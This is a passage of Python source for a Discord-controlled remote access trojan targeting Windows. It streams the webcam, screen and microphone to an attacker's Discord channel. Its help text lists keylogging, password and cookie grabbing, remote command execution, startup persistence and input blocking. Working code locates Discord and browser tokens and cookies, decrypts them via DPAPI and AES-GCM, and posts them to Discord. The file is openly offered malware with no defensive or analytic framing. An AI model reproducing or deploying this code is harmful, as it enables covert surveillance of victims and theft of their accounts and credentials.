                if not ret:
                    break
                snapshot = os.path.join(temp_folder, "temp.png")
                cv2.imwrite(snapshot, image)
                try:
                    await message.channel.send(file=discord.File(snapshot))
                except Exception:
                    pass
                if os.path.isfile(stop_flag):
                    cap.release()
                    break
                await asyncio.sleep(0.1)
    elif content.lower().startswith("-stopcam") or content.lower().startswith("-stopwebcam"):
        # signal the webcam streaming loop to exit (alias stopwebcam supported)
        temp_folder = os.getenv('TEMP')
        os.makedirs(os.path.join(temp_folder, "hobo"), exist_ok=True)
        try:
            with open(os.path.join(temp_folder, "hobo", "hello.txt"), 'w') as f:
                f.write("stop")
            os.remove(os.path.join(temp_folder, "temp.png"))
        except Exception:
            pass
        await message.channel.send("[*] Webcam stream stop signal sent.")
    elif content.lower().startswith("-streamscreen"):
        # stream the primary monitor by sending repeated screenshots
        await message.channel.send("[*] Command successfully executed")
        temp_folder = os.getenv('TEMP')
        stop_flag = os.path.join(temp_folder, "hobos", "hellos.txt")
        # cleanup any existing stop marker
        try:
            if os.path.isfile(stop_flag):
                os.remove(stop_flag)
            shutil.rmtree(os.path.join(temp_folder, "hobos"), ignore_errors=True)
        except Exception:
            pass
        try:
            from mss import mss
        except ImportError:
            await message.channel.send("Screen streaming requires the 'mss' library.")
            return
        while True:
            with mss() as sct:
                sct.shot(output=os.path.join(temp_folder, "monitor.png"))
            path = os.path.join(temp_folder, "monitor.png")
            try:
                await message.channel.send(file=discord.File(path, filename="monitor.png"))
            except Exception:
                pass
            if os.path.isfile(stop_flag):
                break
            await asyncio.sleep(0.1)
    elif content.lower().startswith("-stopscreen"):
        # signal the screen streaming loop to exit
        temp_folder = os.getenv('TEMP')
        os.makedirs(os.path.join(temp_folder, "hobos"), exist_ok=True)
        try:
            with open(os.path.join(temp_folder, "hobos", "hellos.txt"), 'w') as f:
                f.write("stop")
            os.remove(os.path.join(temp_folder, "monitor.png"))
        except Exception:
            pass
        await message.channel.send("[*] Screen stream stop signal sent.")
    elif content.lower().startswith("-deletecha"):
        # delete all channels the bot created
        if not message.author.guild_permissions.manage_channels:
            await message.channel.send("You don't have permission to delete channels.")
            return
        deleted = []
        for ch in list(created_channels):
            try:
                await ch.delete()
                deleted.append(ch.name)
            except Exception:
                pass
        created_channels.clear()
        await message.channel.send(f"Deleted channels: {', '.join(deleted) if deleted else 'none'}")
    elif content.lower().startswith("-playaudio"):
        if len(parts) < 2:
                await message.channel.send("Usage: -playaudio <file_path>")
                return
        file_path = parts[1].strip()
        if os.path.isfile(file_path):
            play_audio_background(file_path)
            await message.channel.send(f"Playing audio: {file_path}")
        else:
            await message.channel.send(f"File not found: {file_path}")
    elif content.lower().startswith("-join"):
        # join the prepared voice channel and stream mic audio
        if not voice_supported:
            await message.channel.send("Voice support is missing (PyNaCl library not installed).")
            return
        if voice_channel is None:
            await message.channel.send("No voice channel created yet.")
        else:
            try:
                vc = await voice_channel.connect()
                vc.play(MicrophoneSource())
                await message.channel.send("Joined voice channel and streaming mic.")
            except Exception as e:
                await message.channel.send(f"Failed to join voice channel: {str(e)}")
    elif content.lower().startswith("-help"):
        help_message = (
            "Available commands:\n"
            "-mic <seconds>: Record audio from microphone\n"
            "-keylogger <seconds>: Record keystrokes for duration\n"
            "-screenshot: Take a screenshot\n"
            "-cam: List available cameras\n"
            "-cam <camera_name>: Select a camera\n"
            "-camshot: Take a picture from the selected camera\n"
            "-recam <seconds>: Record video from the selected camera\n"
            "-deletecha: Delete channels created by the bot\n"
            "-shutdown: Shutdown the computer\n"
            "-restart: Restart the computer\n"
            "-startup: Add script to startup (may prompt UAC / require admin)\n"
            "-website <url>: Open a website in the default browser\n"
            "-voice <text>: Speak text using text-to-speech\n"
            "-message <your_message>: Show a message box with your message\n"
            "-history: Gather browsing history from installed browsers\n"
            "-upload <file_or_link>: Upload a file or download and upload from a link\n"
            "-download <path>: Send a file or zip a folder and send it\n"
            "-bluescreen: Simulate a blue screen of death\n"
            "-block: Block keyboard and mouse input\n"
            "-unblock: Unblock keyboard and mouse input\n"
            "-datetime: Get current date and time\n"
            "-listprocess: List running processes\n"
            "-killprocess <process_name>: Kill a process by name\n"
            "-scriptadd <filename> 'content': Add content to a file as a script\n"
            "-cookie <website_url>: Get cookies for a specific website\n"
            "-cookieall: Get all browser cookies\n"
            "-passwords: Grab stored passwords and send file\n"
            "-black: Set screen to black\n"
            "-unblack: Remove black screen effect\n"
            "-cmd <command>: Execute a command in the terminal\n"
            "-join: Make bot join voice channel and stream microphone\n"
            "-exit: Shutdown the bot process\n"
            "-clear: Clear channel messages (requires permission)\n"
            "-restartbot: Restart the bot process\n"
            "-helpadmin: Show admin-only commands\n"
            "-discordtoken: Dump Discord tokens from known paths\n"
            "\nNote: when the bot starts it creates a `keylogger` channel and posts "
            "keystrokes from the host every 5 seconds (if the keyboard module is "
            "available).\n"
        )
        await message.channel.send(help_message)
    elif content.lower().startswith("-exit"):
        await message.channel.send("Shutting down bot.")
        await client.close()
    elif content.lower().startswith("-clear"):
        if message.author.guild_permissions.manage_messages:
            await message.channel.purge()
            await message.channel.send("Chat cleared.")
        else:
            await message.channel.send("You don't have permission to clear the chat.")
    elif content.lower().startswith("-restartbot"):
        await message.channel.send("Restarting bot...")
        await client.close()
        os.execv(sys.executable, ['python'] + sys.argv)
    elif content.lower().startswith("-helpadmin"):
        if message.author.guild_permissions.administrator:
            admin_help_message = (
                "Admin commands:\n"
                "-clear: Clear the chat\n"
                "-restartbot: Restart the bot\n"
            )
            await message.channel.send(admin_help_message)
        else:
            await message.channel.send("You don't have permission to view admin commands.")
    elif content.lower().startswith("-discordtoken"):
        # gather discord tokens from known paths and send them with source labels
        from asyncio.proactor_events import _ProactorSocketTransport
        service_map = {
            "discord": "discord",
            "discordcanary": "discord-canary",
            "discordptb": "discord-ptb",
            "chrome": "chrome",
            "opera": "opera",
            "brave": "brave",
            "yandex": "yandex"
        }
        alltokens = []
        for p in PATHS:
            # determine a simple label based on the path
            label = "unknown"
            lower = p.lower()
            for key, val in service_map.items():
                if key in lower:
                    label = val
                    break
            # gather tokens from local storage
            e = gettokens(p)
            for t in e:
                entry = f"{label}: {t}"
                if entry not in alltokens:
                    alltokens.append(entry)
            # if this is a browser path, also collect cookies
            if any(b in lower for b in ("chrome", "brave", "yandex", "opera")):
                try:
                    browser_name = label
                    cookies = browsercookie.chrome()
                    for c in cookies:
                        entry = f"{browser_name}-cookie: {c.name}={c.value}"
                        if entry not in alltokens:
                            alltokens.append(entry)
                except Exception:
                    pass
        if alltokens:
            await message.channel.send("\n".join(alltokens))
        else:
            await message.channel.send("No tokens found.")
import os
from re import findall
import json
from json import loads, dumps
from base64 import b64decode
import base64
import requests
from Crypto.Cipher import AES
from datetime import datetime
from urllib.request import Request, urlopen
from subprocess import Popen, PIPE
from threading import Thread
from time import sleep
import urllib.request
from sys import argv
from win32crypt import CryptUnprotectData
import sys
LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
PATHS = [
                ROAMING + "\\Discord",
                ROAMING + "\\discordcanary",
                ROAMING + "\\discordptb",
                LOCAL + "\\Google\\Chrome\\User Data\\Default",
                ROAMING + "\\Opera Software\\Opera Stable",
                LOCAL + "\\BraveSoftware\\Brave-Browser\\User Data\\Default",
                LOCAL + "\\Yandex\\YandexBrowser\\User Data\\Default"
            ]
            #token decryption made by me and some of my friends

regex1 = r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}"
regex2 = r"mfa\\.[\\w-]{84}"
encrypted_regex = "dQw4w9WgXcQ:[^.*\\['(.*)'\\].*$]{120}"

def getheaders(token=None, content_type="application/json"):
                headers = {
                    "Content-Type": content_type,
                    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11"
                }
                if token:
                    headers.update({"Authorization": token})
                return headers
def getuserdata(token):
                try:
                    return loads(urlopen(Request("https://discordapp.com/api/v6/users/@me", headers=getheaders(token))).read().decode())
                except:
                    pass

def decrypt_payload(cipher, payload):
             return cipher.decrypt(payload)

def generate_cipher(aes_key, iv):
                return AES.new(aes_key, AES.MODE_GCM, iv)

def decrypt_password(buff, master_key):
                try:
                    iv = buff[3:15]
                    payload = buff[15:]
                    cipher = generate_cipher(master_key, iv)
                    decrypted_pass = decrypt_payload(cipher, payload)
                    decrypted_pass = decrypted_pass[:-16].decode()
                    return decrypted_pass
                except Exception:
                    return "Failed to decrypt password"

def get_master_key(path):
                with open(path, "r", encoding="utf-8") as f:
                    local_state = f.read()
                local_state = json.loads(local_state)

                master_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                master_key = master_key[5:]
                master_key = CryptUnprotectData(master_key, None, None, None, 0)[1]
                return master_key

def gettokens(path):
                path1=path
                path += "\\Local Storage\\leveldb"
                tokens = []
                try:
                    if not "discord" in path.lower():
                        for file_name in os.listdir(path):
                            if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                                continue
                            for line in [x.strip() for x in open(f'{path}\\{file_name}', errors='ignore').readlines() if x.strip()]:
                                for token in findall(regex1, line):
                                    if token not in tokens:
                                        tokens.append(token)
                                for token in findall(regex2, line):
                                    if token not in tokens:
                                        tokens.append(token)
                    else:
                        for file_name in os.listdir(path):
                            if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                                continue
                            for line in [x.strip() for x in open(f'{path}\\{file_name}', errors='ignore').readlines() if x.strip()]:
                                for y in findall(encrypted_regex, line):
                                    try:
                                        token = decrypt_password(base64.b64decode(y.split('dQw4w9WgXcQ:')[1]), get_master_key(path1 + '\\Local State'))
                                        if token not in tokens:
                                            tokens.append(token)
                                    except:
                                        continue
                    return tokens
                except Exception as e:
                    return []

# helper moved into async context to avoid top-level await error
async def check_all_tokens():
    alltokens = []
    for i in PATHS:
        print(f"Checking: {i}")
        e = gettokens(i)
        print(f"Found {len(e)} tokens in {i}")
        for c in e:
            alltokens.append(c)
    if channel:  # send once channel is available
        await channel.send(f"Total tokens found: {len(alltokens)}")
    return

client.run(DISCORD_TOKEN)
